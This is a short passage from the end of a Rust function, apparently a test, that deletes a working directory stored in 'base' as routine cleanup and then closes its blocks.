        let _ = std::fs::remove_dir_all(&base);
    }
}
